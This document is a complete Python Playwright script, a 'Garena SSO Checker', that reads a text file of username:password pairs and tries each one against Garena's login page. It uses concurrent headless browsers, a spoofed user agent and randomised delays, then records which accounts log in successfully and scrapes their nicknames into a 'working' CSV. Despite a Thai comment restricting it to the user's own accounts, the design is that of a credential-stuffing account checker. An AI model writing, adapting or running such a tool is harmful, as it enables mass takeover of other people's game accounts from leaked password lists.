# Bot.py — Garena SSO Checker
# ใช้กับ "บัญชีของคุณเอง" เท่านั้น
import asyncio, csv, os, sys, time, random, re
from pathlib import Path
from typing import Optional, Tuple, List, Dict, Set
import yaml
from playwright.async_api import async_playwright, Browser, Page

DEFAULT_CONF = {
    "login_url": "https://sso.garena.com/universal/login?locale=th",
    "profile_urls": ["https://account.garena.com/profile","https://account.garena.com/"],
    "timeout_ms": 25000,
    "pause_between": 0.8,
    "jitter_range": [0.15,0.45],
    "headless": True,
    "concurrency": 3,
    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "resumable": True,
}
WORKING_CSV="results/working.csv";FAILED_CSV="results/failed.csv";LOG_FILE="logs/log.txt";DEBUG_DIR="debug_dom"

FAIL_KEYWORDS=["invalid","incorrect","wrong","error","failed","try again","ไม่ถูกต้อง","ล้มเหลว","ผิดพลาด","ไม่สำเร็จ","กรอก"]
NICKNAME_SELECTORS=['[data-testid="display-name"]','input[name="displayName"]','.profile-name','.user-name','.nickname','h1','h2','span.user-name']
LOGIN_INDICATOR_SELECTORS=['input[name="username"]','input[type="email"]','input[name="password"]','button[type="submit"]']

def log(msg:str):
    ts=time.strftime("%Y-%m-%d %H:%M:%S")
    line=f"[{ts}] {msg}"
    print(line)
    Path("logs").mkdir(exist_ok=True,parents=True)
    with open(LOG_FILE,"a",encoding="utf-8") as f:f.write(line+"\n")

def load_conf()->Dict:
    conf=DEFAULT_CONF.copy()
    if os.path.exists("config.yaml"):
        with open("config.yaml","r",encoding="utf-8") as f:
            loaded=yaml.safe_load(f) or {};conf.update(loaded)
    return conf

def wait_for_any_txt()->str:
    print("=== กำลังรอไฟล์ .txt (ชื่ออะไรก็ได้) ให้วางข้าง Bot.py ===")
    seen=set()
    while True:
        files=[p for p in Path(".").glob("*.txt") if os.path.getsize(p)>5]
        for f in files:
            if f.name not in seen:
                seen.add(f.name)
                print(f"เจอไฟล์ {f.name} — เริ่มใช้งาน")
                return f.name
        time.sleep(2)

def read_credentials(path:str)->List[Tuple[str,str]]:
    creds=[];seen=set()
    with open(path,"r",encoding="utf-8") as f:
        for line in f:
            s=line.strip()
            if not s or ":" not in s:continue
            u,p=s.split(":",1)
            key=f"{u.strip()}:{p.strip()}"
            if key in seen:continue
            seen.add(key);creds.append((u.strip(),p.strip()))
    return creds

def load_done_sets(resumable: bool)->Tuple[Set[str],Set[str]]:
    done_good,done_bad=set(),set()
    if resumable and os.path.exists(WORKING_CSV):
        with open(WORKING_CSV,"r",encoding="utf-8") as f:
            for i,row in enumerate(csv.reader(f)):
                if i==0:continue
                if row and row[0]:done_good.add(row[0])
    if resumable and os.path.exists(FAILED_CSV):
        with open(FAILED_CSV,"r",encoding="utf-8") as f:
            for i,row in enumerate(csv.reader(f)):
                if i==0:continue
                if row and row[0]:done_bad.add(row[0])
    return done_good,done_bad

def body_has_fail_keyword(html_lower:str)->Optional[str]:
    for kw in FAIL_KEYWORDS:
        if kw in html_lower:return kw
    return None

async def is_still_on_login(page:Page)->bool:
    for sel in LOGIN_INDICATOR_SELECTORS:
        if await page.query_selector(sel):return True
    return False

async def extract_nickname(page:Page)->Optional[str]:
    for sel in NICKNAME_SELECTORS:
        el=await page.query_selector(sel)
        if not el:continue
        tag=(await el.evaluate("e=>e.tagName||''")).lower()
        try:
            val=await (el.input_value() if tag=="input" else el.inner_text())
            if val:
                name=val.strip().replace("\n"," ")
                if 1<=len(name)<=120:return name
        except:continue
    return None

async def fill_and_submit_login(page:Page,username:str,password:str)->None:
    candidates_user=['input[name="username"]','input[type="email"]','input[type="text"]']
    candidates_pass=['input[name="password"]','input[type="password"]']
    for sel in candidates_user:
        el=await page.query_selector(sel)
        if el:await el.fill(username);break
    for sel in candidates_pass:
        el=await page.query_selector(sel)
        if el:await el.fill(password);break
    btn=await page.query_selector('button[type="submit"], text=/log\\s*in/i')
    if btn:await btn.click()
    else:
        el=await page.query_selector(candidates_pass[0])
        if el:await el.press("Enter")

async def login_then_get_profile(browser:Browser,conf:Dict,username:str,password:str)->Tuple[Optional[str],str]:
    context=await browser.new_context(user_agent=conf.get("user_agent"))
    page=await context.new_page()
    try:
        await page.goto(conf["login_url"],wait_until="domcontentloaded")
        await fill_and_submit_login(page,username,password)
        try:await page.wait_for_load_state("networkidle",timeout=conf["timeout_ms"])
        except:await page.wait_for_timeout(1500)
        html=await page.content();lower=html.lower()
        if await is_still_on_login(page):
            kw=body_has_fail_keyword(lower);await context.close()
            return None,f"login_fail:{kw or 'login_form_present'}"
        nickname=None
        for url in conf["profile_urls"]:
            try:
                await page.goto(url,wait_until="domcontentloaded")
                await page.wait_for_timeout(600)
                nickname=await extract_nickname(page)
                if nickname:break
            except Exception as e:log(f"visit profile warn [{username}] {url}: {e}")
        if not nickname:
            Path(DEBUG_DIR).mkdir(exist_ok=True,parents=True)
            dump=f"{DEBUG_DIR}/last_{re.sub(r'[^a-zA-Z0-9_.-]+','_',username)}_{int(time.time())}.html"
            html2=await page.content()
            with open(dump,"w",encoding="utf-8") as f:f.write(html2)
            kw=body_has_fail_keyword(html2.lower());await context.close()
            return None,f"{'login_fail:'+kw if kw else 'no_nickname_selector'}; saved:{dump}"
        await context.close();return nickname,"ok"
    except Exception as e:
        await context.close();return None,f"exception:{e}"

async def worker(sema:asyncio.Semaphore,browser:Browser,conf:Dict,job,results):
    u,p=job
    async with sema:
        log(f"start {u}")
        nick,reason=await login_then_get_profile(browser,conf,u,p)
        results.append((u,nick,reason))
        base=float(conf.get("pause_between",0.8));jr=conf.get("jitter_range",[0.15,0.45])
        await asyncio.sleep(base+random.uniform(jr[0],jr[1]))

async def main_cli():
    conf=load_conf()
    creds_path=wait_for_any_txt()
    Path("results").mkdir(exist_ok=True,parents=True)
    Path("logs").mkdir(exist_ok=True,parents=True)
    if not os.path.exists(WORKING_CSV):
        with open(WORKING_CSV,"w",newline="",encoding="utf-8") as f:csv.writer(f).writerow(["username","nickname"])
    if not os.path.exists(FAILED_CSV):
        with open(FAILED_CSV,"w",newline="",encoding="utf-8") as f:csv.writer(f).writerow(["username","reason"])
    creds=read_credentials(creds_path)
    done_good,done_bad=load_done_sets(resumable=conf.get("resumable",True))
    todo=[(u,p) for (u,p) in creds if u not in done_good and u not in done_bad]
    if not todo:log("ไม่มีงานค้างให้ทำ");return
    async with async_playwright() as pw:
        browser=await pw.chromium.launch(headless=conf.get("headless",True))
        sema=asyncio.Semaphore(conf.get("concurrency",3))
        results=[]
        tasks=[asyncio.create_task(worker(sema,browser,conf,job,results)) for job in todo]
        await asyncio.gather(*tasks);await browser.close()
    ok_count=0;fail_count=0
    with open(WORKING_CSV,"a",newline="",encoding="utf-8") as wf,\
         open(FAILED_CSV,"a",newline="",encoding="utf-8") as ff:
        w_ok=csv.writer(wf);w_fail=csv.writer(ff)
        for u,nick,reason in results:
            if nick:w_ok.writerow([u,nick]);ok_count+=1
            else:w_fail.writerow([u,reason]);fail_count+=1
    log(f"SUMMARY ok={ok_count} fail={fail_count} total={len(results)}");log("done.")

if __name__=="__main__":asyncio.run(main_cli())